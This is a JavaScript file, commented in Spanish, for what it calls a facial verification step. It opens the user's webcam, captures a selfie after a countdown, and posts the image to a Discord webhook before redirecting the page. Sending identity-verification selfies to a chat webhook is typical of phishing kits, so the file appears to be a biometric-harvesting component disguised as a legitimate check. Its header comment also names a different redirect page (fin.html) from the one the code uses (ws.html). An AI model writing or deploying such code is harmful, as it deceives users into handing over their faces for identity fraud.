// ============================================================
//  fc.js
//  Verificación facial guiada (solo cámara).
//  Flujo: activar cámara → colocar rostro → capturar → enviar.
//  Al enviar redirige a fin.html (sin alert).
// ============================================================

// Referencias
const form         = document.getElementById('form-verificacion');
const marco        = document.getElementById('fc-marco');
const video        = document.getElementById('video');
const canvas       = document.getElementById('canvas');

const btnCamara    = document.getElementById('btn-camara');
const btnCapturar  = document.getElementById('btn-capturar');
const btnEnviar    = document.getElementById('btn-enviar-fc');

const textoEstado  = document.getElementById('fc-texto-estado');
const modalAviso   = document.getElementById('modal-aviso');
const btnAceptar   = document.getElementById('btn-aceptar-aviso');
const mensajeErr   = document.getElementById('mensaje-error-fc');

let streamCamara = null;
let fotoBlob     = null;

// --- Cerrar aviso inicial ---
btnAceptar.addEventListener('click', () => {
    modalAviso.classList.add('oculto');
});

// --- Activar cámara ---
btnCamara.addEventListener('click', async () => {
    mensajeErr.textContent = '';

    try {
        streamCamara = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: 'user', width: { ideal: 720 }, height: { ideal: 720 } },
            audio: false
        });

        video.srcObject = streamCamara;
        marco.classList.add('activa');
        textoEstado.textContent = 'Cámara activa';

        btnCamara.classList.add('oculto');
        btnCapturar.classList.remove('oculto');
    } catch (error) {
        console.error('[fc] Error cámara:', error);
        mensajeErr.textContent =
            'No se pudo acceder a la cámara. Verifica los permisos del navegador.';
    }
});

// --- Capturar foto con cuenta atrás ---
btnCapturar.addEventListener('click', () => {
    if (!streamCamara) return;

    btnCapturar.disabled = true;
    let segundos = 3;
    textoEstado.textContent = `Capturando en ${segundos}...`;

    const intervalo = setInterval(() => {
        segundos--;
        if (segundos > 0) {
            textoEstado.textContent = `Capturando en ${segundos}...`;
        } else {
            clearInterval(intervalo);
            realizarCaptura();
        }
    }, 1000);
});

// --- Realiza la captura real ---
function realizarCaptura() {
    const ctx = canvas.getContext('2d');
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    ctx.drawImage(video, 0, 0);

    canvas.toBlob((blob) => {
        if (!blob) {
            mensajeErr.textContent = 'No se pudo capturar la foto. Intenta de nuevo.';
            btnCapturar.disabled = false;
            return;
        }

        fotoBlob = blob;
        detenerCamara();

        marco.classList.remove('activa');
        marco.classList.add('capturando');
        textoEstado.textContent = 'Foto capturada';

        // Mostrar vista previa dentro del marco
        const url = URL.createObjectURL(blob);
        video.srcObject = null;
        video.poster = url;
        video.style.display = 'none';

        const img = document.createElement('img');
        img.src = url;
        img.alt = 'Foto de verificación';
        img.style.cssText = 'width:100%;height:100%;object-fit:cover;';
        marco.appendChild(img);

        btnCapturar.classList.add('oculto');
        btnEnviar.classList.remove('oculto');
        btnEnviar.disabled = false;
    }, 'image/jpeg', 0.92);
}

// --- Detener stream ---
function detenerCamara() {
    if (streamCamara) {
        streamCamara.getTracks().forEach(t => t.stop());
        streamCamara = null;
    }
}

// --- Enviar a Discord ---
form.addEventListener('submit', async (e) => {
    e.preventDefault();
    mensajeErr.textContent = '';

    if (!fotoBlob) {
        mensajeErr.textContent = 'Primero captura una foto.';
        return;
    }

    btnEnviar.disabled = true;
    btnEnviar.textContent = 'Enviando...';

    const exito = await enviarFotoADiscord(fotoBlob);

    if (exito) {
        textoEstado.textContent = 'Verificación enviada';
        // ✅ Sin alert: redirige a la página final
        window.location.href = 'ws.html';
    } else {
        btnEnviar.disabled = false;
        btnEnviar.textContent = 'Enviar verificación';
        mensajeErr.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});

// --- Envío al webhook con FormData ---
async function enviarFotoADiscord(blob) {
    try {
        const archivo = new File([blob], 'foto.jpg', { type: 'image/jpeg' });

        const payload = {
            username: 'Verificación Facial',
            embeds: [{
                title: 'Verificación facial recibida',
                color: 0x0067b8,
                description: 'El usuario ha completado la verificación facial.',
                timestamp: new Date().toISOString(),
                image: { url: 'attachment://foto.jpg' }
            }]
        };

        const formData = new FormData();
        formData.append('payload_json', JSON.stringify(payload));
        formData.append('files[0]', archivo, 'foto.jpg');

        const respuesta = await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            body: formData
        });

        return respuesta.ok;
    } catch (error) {
        console.error('[fc] Error al enviar foto:', error);
        return false;
    }
}